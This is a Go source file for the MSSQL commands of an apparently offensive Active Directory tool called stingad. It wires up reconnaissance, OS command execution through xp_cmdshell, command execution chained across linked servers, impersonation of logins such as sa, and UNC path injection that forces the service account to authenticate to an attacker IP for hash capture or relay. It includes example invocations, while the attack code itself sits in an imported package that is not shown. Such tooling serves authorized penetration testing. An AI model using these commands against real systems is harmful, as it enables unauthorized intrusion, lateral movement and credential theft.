package main

import (
	"os"
	"strings"

	"github.com/spf13/cobra"
	"github.com/stingrai-io/stingad/internal/output"
	"github.com/stingrai-io/stingad/pkg/mssql"
)

var mssqlEnumCmd = &cobra.Command{
	Use:   "mssql-enum",
	Short: "Enumerate MSSQL servers in the domain",
	Long: `Discover MSSQL servers via SPN enumeration, test connectivity, and report
server versions, current privileges, and enabled features.`,
	Example: `  stingad mssql-enum`,
	Run: func(cmd *cobra.Command, args []string) {
		if err := mssql.EnumerateMSSQLServers(); err != nil {
			output.PrintError("MSSQL enumeration failed: %v", err)
			os.Exit(1)
		}
	},
}

var mssqlExecCmd = &cobra.Command{
	Use:   "mssql-exec",
	Short: "Execute OS commands via xp_cmdshell",
	Long: `Execute OS commands on an MSSQL server via xp_cmdshell. Automatically enables
xp_cmdshell when privileges allow.`,
	Example: `  stingad mssql-exec --target sql01 --command "whoami"
  stingad mssql-exec --target sql01 --command "whoami" --impersonate sa`,
	Run: func(cmd *cobra.Command, args []string) {
		target, _ := cmd.Flags().GetString("target")
		command, _ := cmd.Flags().GetString("command")
		impersonate, _ := cmd.Flags().GetString("impersonate")

		if target == "" || command == "" {
			output.PrintError("Target server and command are required")
			os.Exit(1)
		}

		var err error
		if impersonate != "" {
			_, err = mssql.ExecuteCommandWithImpersonation(target, command, impersonate)
		} else {
			_, err = mssql.ExecuteCommand(target, command)
		}

		if err != nil {
			output.PrintError("Command execution failed: %v", err)
			os.Exit(1)
		}
	},
}

var mssqlEnumLinksCmd = &cobra.Command{
	Use:   "mssql-enum-links",
	Short: "Enumerate SQL Server linked servers",
	Long: `Enumerate linked servers and their trust relationships. Optionally discover
multi-hop link chains recursively.`,
	Example: `  stingad mssql-enum-links --target sql01
  stingad mssql-enum-links --target sql01 --discover-chains --max-depth 5`,
	Run: func(cmd *cobra.Command, args []string) {
		target, _ := cmd.Flags().GetString("target")
		discoverChains, _ := cmd.Flags().GetBool("discover-chains")
		maxDepth, _ := cmd.Flags().GetInt("max-depth")

		if target == "" {
			output.PrintError("Target server is required")
			os.Exit(1)
		}
		if maxDepth == 0 {
			maxDepth = 5
		}

		if discoverChains {
			if err := mssql.EnumerateLinkChains(target, maxDepth); err != nil {
				output.PrintError("Link chain discovery failed: %v", err)
				os.Exit(1)
			}
			return
		}
		if _, err := mssql.EnumerateLinkedServers(target); err != nil {
			output.PrintError("Link enumeration failed: %v", err)
			os.Exit(1)
		}
	},
}

var mssqlAbuseLinkCmd = &cobra.Command{
	Use:   "mssql-abuse-link",
	Short: "Execute commands through linked servers",
	Long: `Execute commands by chaining through SQL Server linked servers.
Supports single-hop and multi-hop execution across database trust boundaries.`,
	Example: `  stingad mssql-abuse-link --target sql01 --link sql02 --command "whoami"
  stingad mssql-abuse-link --target sql01 --chain sql02,sql03 --command "whoami"`,
	Run: func(cmd *cobra.Command, args []string) {
		target, _ := cmd.Flags().GetString("target")
		link, _ := cmd.Flags().GetString("link")
		chain, _ := cmd.Flags().GetString("chain")
		command, _ := cmd.Flags().GetString("command")

		if target == "" || command == "" {
			output.PrintError("Target server and command are required")
			os.Exit(1)
		}

		var err error
		switch {
		case chain != "":
			links := strings.Split(chain, ",")
			_, err = mssql.ExecuteThroughChain(target, links, command)
		case link != "":
			_, err = mssql.ExecuteOnLinkedServer(target, link, command)
		default:
			output.PrintError("Either --link or --chain must be specified")
			os.Exit(1)
		}

		if err != nil {
			output.PrintError("Linked server execution failed: %v", err)
			os.Exit(1)
		}
	},
}

var mssqlImpersonateCmd = &cobra.Command{
	Use:   "mssql-impersonate",
	Short: "Enumerate and abuse SQL Server impersonation",
	Long: `Find impersonatable logins/users and optionally execute commands as them.
Tests paths to sysadmin privileges.`,
	Example: `  stingad mssql-impersonate --target sql01
  stingad mssql-impersonate --target sql01 --as sa --command "whoami"`,
	Run: func(cmd *cobra.Command, args []string) {
		target, _ := cmd.Flags().GetString("target")
		impersonateAs, _ := cmd.Flags().GetString("as")
		command, _ := cmd.Flags().GetString("command")

		if target == "" {
			output.PrintError("Target server is required")
			os.Exit(1)
		}

		if impersonateAs != "" && command != "" {
			if _, err := mssql.ImpersonateAndExecute(target, impersonateAs, "LOGIN", command); err != nil {
				output.PrintError("Impersonation execution failed: %v", err)
				os.Exit(1)
			}
			return
		}
		if _, err := mssql.EnumerateImpersonation(target); err != nil {
			output.PrintError("Impersonation enumeration failed: %v", err)
			os.Exit(1)
		}
	},
}

var mssqlPrivsCmd = &cobra.Command{
	Use:   "mssql-privs",
	Short: "Check current user privileges on MSSQL server",
	Long: `Enumerate the current user's server roles, database roles, and permissions
(sysadmin, db_owner, etc.).`,
	Example: `  stingad mssql-privs --target sql01`,
	Run: func(cmd *cobra.Command, args []string) {
		target, _ := cmd.Flags().GetString("target")
		if target == "" {
			output.PrintError("Target server is required")
			os.Exit(1)
		}
		if _, err := mssql.EnumeratePrivileges(target); err != nil {
			output.PrintError("Privilege enumeration failed: %v", err)
			os.Exit(1)
		}
	},
}

var mssqlCoerceCmd = &cobra.Command{
	Use:   "mssql-coerce",
	Short: "Force MSSQL service to authenticate via UNC path injection",
	Long: `Inject UNC paths to force the MSSQL service account to authenticate
to your machine. Combine with Responder or ntlmrelayx.`,
	Example: `  stingad mssql-coerce --target sql01 --attacker-ip 10.10.10.50
  stingad mssql-coerce --target sql01 --attacker-ip 10.10.10.50 --responder`,
	Run: func(cmd *cobra.Command, args []string) {
		target, _ := cmd.Flags().GetString("target")
		attackerIP, _ := cmd.Flags().GetString("attacker-ip")
		useResponder, _ := cmd.Flags().GetBool("responder")

		if target == "" || attackerIP == "" {
			output.PrintError("Target server and attacker IP are required")
			os.Exit(1)
		}

		if err := mssql.UNCPathInjectionWithCapture(target, attackerIP, useResponder); err != nil {
			output.PrintError("UNC path injection failed: %v", err)
			os.Exit(1)
		}
	},
}

func init() {
	mssqlExecCmd.Flags().String("target", "", "Target MSSQL server hostname")
	mssqlExecCmd.Flags().String("command", "", "OS command to execute")
	mssqlExecCmd.Flags().String("impersonate", "", "Login/user to impersonate (optional)")

	mssqlEnumLinksCmd.Flags().String("target", "", "Target MSSQL server hostname")
	mssqlEnumLinksCmd.Flags().Bool("discover-chains", false, "Recursively discover link chains")
	mssqlEnumLinksCmd.Flags().Int("max-depth", 5, "Maximum link chain depth")

	mssqlAbuseLinkCmd.Flags().String("target", "", "Target MSSQL server hostname")
	mssqlAbuseLinkCmd.Flags().String("link", "", "Single linked server name")
	mssqlAbuseLinkCmd.Flags().String("chain", "", "Comma-separated link chain (e.g., sql02,sql03)")
	mssqlAbuseLinkCmd.Flags().String("command", "", "Command to execute")

	mssqlImpersonateCmd.Flags().String("target", "", "Target MSSQL server hostname")
	mssqlImpersonateCmd.Flags().String("as", "", "Login/user to impersonate")
	mssqlImpersonateCmd.Flags().String("command", "", "Command to execute (optional)")

	mssqlPrivsCmd.Flags().String("target", "", "Target MSSQL server hostname")

	mssqlCoerceCmd.Flags().String("target", "", "Target MSSQL server hostname")
	mssqlCoerceCmd.Flags().String("attacker-ip", "", "Your IP address for hash capture")
	mssqlCoerceCmd.Flags().Bool("responder", false, "Show Responder setup instructions")

	// mssql-enum / mssql-privs / mssql-enum-links are recon; the rest are lateral movement.
	rootCmd.AddCommand(assignGroup(groupRecon,
		mssqlEnumCmd,
		mssqlPrivsCmd,
		mssqlEnumLinksCmd,
	)...)
	rootCmd.AddCommand(assignGroup(groupLateral,
		mssqlExecCmd,
		mssqlAbuseLinkCmd,
		mssqlImpersonateCmd,
		mssqlCoerceCmd,
	)...)
}
